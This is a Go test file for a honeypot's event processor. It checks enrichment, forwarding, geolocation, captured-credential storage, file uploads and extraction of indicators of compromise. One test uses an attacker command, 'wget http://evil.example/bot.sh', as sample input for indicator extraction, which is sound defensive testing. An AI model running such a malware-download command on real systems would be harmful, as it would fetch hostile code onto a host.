/*
©AngelaMos | 2026
processor_test.go

Tests for what the processor makes of an event, and where it sends it

memoryStore stands in for PostgreSQL. It drops detections, and those are
checked on a real database, by serve_test.go of the cli package.

Tests:
  The feed gets an enriched copy, and other subscribers see the original
  A blocked stream does not hold up storage, and gets its backlog later
  Only connections and web requests count as sessions of an attacker
  The location reaches the event, the attacker and the feed
  A login becomes a credential, also with a key or with a blank password
  The content of an upload reaches the store, but not the feed
  A private address is no indicator, and a tool is stored with its attacker

Connects to:
  processor.go, forwarder.go - the code under test
  bus_test.go, publisher_test.go - have testEvent() and capturedSession()
  ioc.go - NewExtractor() finds the indicators and the tools
*/

package event

import (
	"context"
	"sync"
	"sync/atomic"
	"testing"
	"time"

	"github.com/rs/zerolog"
	"github.com/stretchr/testify/assert"
	"github.com/stretchr/testify/require"

	"github.com/CarterPerez-dev/hive/internal/config"
	"github.com/CarterPerez-dev/hive/internal/intel"
	"github.com/CarterPerez-dev/hive/pkg/types"
)

const (
	waitTime = 5 * time.Second
	waitTick = 5 * time.Millisecond
)

type memoryStore struct {
	mu          sync.Mutex
	events      []*types.Event
	credentials []*types.Credential
	attackers   []*types.Attacker
	files       []*types.CapturedFile
	iocs        []*types.IOC
}

func (s *memoryStore) InsertEvent(
	_ context.Context, ev *types.Event,
) error {
	s.mu.Lock()
	defer s.mu.Unlock()
	s.events = append(s.events, ev)
	return nil
}

func (s *memoryStore) UpsertAttacker(
	_ context.Context, a *types.Attacker,
) error {
	s.mu.Lock()
	defer s.mu.Unlock()
	s.attackers = append(s.attackers, a)
	return nil
}

func (s *memoryStore) InsertFile(
	_ context.Context, f *types.CapturedFile,
) error {
	s.mu.Lock()
	defer s.mu.Unlock()
	s.files = append(s.files, f)
	return nil
}

func (s *memoryStore) UpsertIOCs(
	_ context.Context, iocs []*types.IOC,
) error {
	s.mu.Lock()
	defer s.mu.Unlock()
	s.iocs = append(s.iocs, iocs...)
	return nil
}

func (s *memoryStore) InsertCredential(
	_ context.Context, c *types.Credential,
) error {
	s.mu.Lock()
	defer s.mu.Unlock()
	s.credentials = append(s.credentials, c)
	return nil
}

func (*memoryStore) InsertDetection(
	context.Context, *types.MITREDetection,
) error {
	return nil
}

func (s *memoryStore) storedEvents() int {
	s.mu.Lock()
	defer s.mu.Unlock()
	return len(s.events)
}

type atlas map[string]*types.GeoInfo

func (a atlas) Resolve(ip string) (*types.GeoInfo, error) {
	return a[ip], nil
}

type singleTechnique string

func (id singleTechnique) Detect(
	*types.Event,
) []*types.MITREDetection {
	return []*types.MITREDetection{{TechniqueID: string(id)}}
}

type blockedStream struct {
	release chan struct{}
	events  atomic.Int64
}

func (s *blockedStream) PublishEvent(
	ctx context.Context, _ *types.Event,
) error {
	select {
	case <-ctx.Done():
		return ctx.Err()
	case <-s.release:
		s.events.Add(1)
		return nil
	}
}

func start(
	t *testing.T, run func(ctx context.Context) error,
) {
	t.Helper()

	ctx, cancel := context.WithCancel(context.Background())
	stopped := make(chan struct{})
	go func() {
		defer close(stopped)
		_ = run(ctx)
	}()
	t.Cleanup(func() {
		cancel()
		<-stopped
	})
}

func processAll(
	t *testing.T, events ...*types.Event,
) (*memoryStore, <-chan *types.Event) {
	t.Helper()
	return processLocated(t, nil, events...)
}

func processLocated(
	t *testing.T, geo GeoResolver, events ...*types.Event,
) (*memoryStore, <-chan *types.Event) {
	t.Helper()

	bus, feed := NewBus(), NewBus()
	processed := feed.Subscribe(len(events), config.TopicAll)
	stored := &memoryStore{}
	proc := NewProcessor(
		1, bus, feed, stored, geo, nil,
		intel.NewExtractor(), zerolog.Nop(),
	)
	for _, ev := range events {
		bus.Publish(config.TopicAll, ev)
	}
	bus.Shutdown()
	require.NoError(t, proc.Start(t.Context()))
	return stored, processed
}

func TestProcessedEventsReachTheFeed(t *testing.T) {
	bus, feed := NewBus(), NewBus()
	other := bus.Subscribe(1, config.TopicAll)
	processed := feed.Subscribe(1, config.TopicAll)
	start(t, NewProcessor(
		1, bus, feed, &memoryStore{}, nil,
		singleTechnique("T1105"), nil, zerolog.Nop(),
	).Start)

	published := testEvent(config.TopicCommand)
	published.Tags = append(make([]string, 0, 4), "from-service")
	bus.Publish(config.TopicCommand, published)

	untouched, enriched := <-other, <-processed
	assert.Equal(t, []string{"from-service", "T1105"}, enriched.Tags)
	assert.False(t, enriched.ReceivedAt.IsZero())
	assert.Equal(t, []string{"from-service"}, untouched.Tags)
	assert.Empty(t, untouched.Tags[:2][1])
	assert.True(t, untouched.ReceivedAt.IsZero())
}

func TestBlockedStreamDoesNotHoldUpStorage(t *testing.T) {
	bus, feed := NewBus(), NewBus()
	stored := &memoryStore{}
	stream := &blockedStream{release: make(chan struct{})}
	start(t, NewProcessor(
		2, bus, feed, stored, nil, nil, nil, zerolog.Nop(),
	).Start)
	start(t, NewForwarder(feed, stream, zerolog.Nop()).Start)

	const events = 100
	for range events {
		bus.Publish(
			config.TopicCommand, testEvent(config.TopicCommand),
		)
	}
	require.Eventually(t, func() bool {
		return stored.storedEvents() == events
	}, waitTime, waitTick)
	assert.Zero(t, stream.events.Load())

	close(stream.release)
	require.Eventually(t, func() bool {
		return stream.events.Load() == events
	}, waitTime, waitTick, "the backlog is forwarded later")
}

func TestWebRequestsCountAsSessions(t *testing.T) {
	var events []*types.Event
	for _, kind := range []types.EventType{
		types.EventConnect, types.EventRequest,
		types.EventScan, types.EventCommand, types.EventDisconnect,
	} {
		ev := testEvent(config.TopicAll)
		ev.EventType = kind
		events = append(events, ev)
	}

	stored, _ := processAll(t, events...)
	sessions := 0
	for _, a := range stored.attackers {
		sessions += a.TotalSessions
	}
	assert.Equal(t, 2, sessions)
}

func TestLocationReachesEventsAttackersAndTheFeed(t *testing.T) {
	sweden := &types.GeoInfo{
		CountryCode: "SE", Country: "Sweden", City: "Linköping",
		Latitude: 58.4167, Longitude: 15.6167,
		ASN: 29518, Org: "Bredband2 AB",
	}
	stored, processed := processLocated(
		t, atlas{"203.0.113.7": sweden},
		New(capturedSession("203.0.113.7"), types.EventConnect, nil),
		New(capturedSession("198.51.100.9"), types.EventConnect, nil),
	)

	require.Len(t, stored.events, 2)
	assert.Equal(t, sweden, stored.events[0].Geo)
	assert.Nil(t, stored.events[1].Geo)
	require.Len(t, stored.attackers, 2)
	assert.Equal(t, *sweden, stored.attackers[0].Geo)
	assert.Zero(t, stored.attackers[1].Geo)
	assert.Equal(t, sweden, (<-processed).Geo)
}

func TestLoginsAreStoredAsCredentials(t *testing.T) {
	const publicKey = "ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIA"
	sess := capturedSession("203.0.113.7")
	keyLogin := New(sess, types.EventLoginSuccess, map[string]string{
		"username":    "root",
		"auth_method": "publickey",
		"public_key":  publicKey,
	})
	blankLogin := New(sess, types.EventLoginFailed, map[string]string{
		"username":    "admin",
		"auth_method": "password",
		"password":    "",
	})
	command := New(sess, types.EventCommand, map[string]string{
		"username": "nobody",
	})

	stored, _ := processAll(t, keyLogin, blankLogin, command)
	assert.Equal(t, []*types.Credential{
		{
			SessionID:   sess.ID,
			Timestamp:   keyLogin.Timestamp,
			ServiceType: sess.ServiceType,
			SourceIP:    sess.SourceIP,
			Username:    "root",
			PublicKey:   publicKey,
			AuthMethod:  "publickey",
			Success:     true,
		},
		{
			SessionID:   sess.ID,
			Timestamp:   blankLogin.Timestamp,
			ServiceType: sess.ServiceType,
			SourceIP:    sess.SourceIP,
			Username:    "admin",
			Password:    new(""),
			AuthMethod:  "password",
		},
	}, stored.credentials)
}

func TestUploadIsStoredButNotStreamed(t *testing.T) {
	upload := New(
		capturedSession("203.0.113.7"), types.EventFileUpload,
		map[string]string{"filename": "bot.elf"},
	)
	upload.File = &types.CapturedFile{
		Filename: "bot.elf", Content: []byte("\x7fELF"),
	}

	stored, processed := processAll(t, upload)
	assert.Equal(t, []*types.CapturedFile{upload.File}, stored.files)
	assert.Nil(t, (<-processed).File)
}

func TestIndicatorsAndToolsAreStored(t *testing.T) {
	sess := capturedSession("203.0.113.7")
	stored, _ := processAll(t,
		New(sess, types.EventLoginSuccess, map[string]string{
			"username": "root", "client_version": "SSH-2.0-paramiko_3.4.0",
		}),
		New(sess, types.EventCommand, map[string]string{
			"command": "wget http://evil.example/bot.sh",
		}),
	)

	var values []string
	for _, ioc := range stored.iocs {
		values = append(values, ioc.Value)
	}
	assert.Equal(t, []string{
		"203.0.113.7",
		"203.0.113.7", "http://evil.example/bot.sh", "evil.example",
	}, values)

	require.Len(t, stored.attackers, 2)
	assert.Equal(t, "paramiko", stored.attackers[0].ToolFamily)
	assert.Empty(t, stored.attackers[1].ToolFamily)
}

func TestPrivateSourceIsNoIndicator(t *testing.T) {
	stored, _ := processAll(t, New(
		capturedSession("192.168.1.100"), types.EventConnect, nil,
	))
	assert.Len(t, stored.events, 1)
	assert.Empty(t, stored.iocs)
}
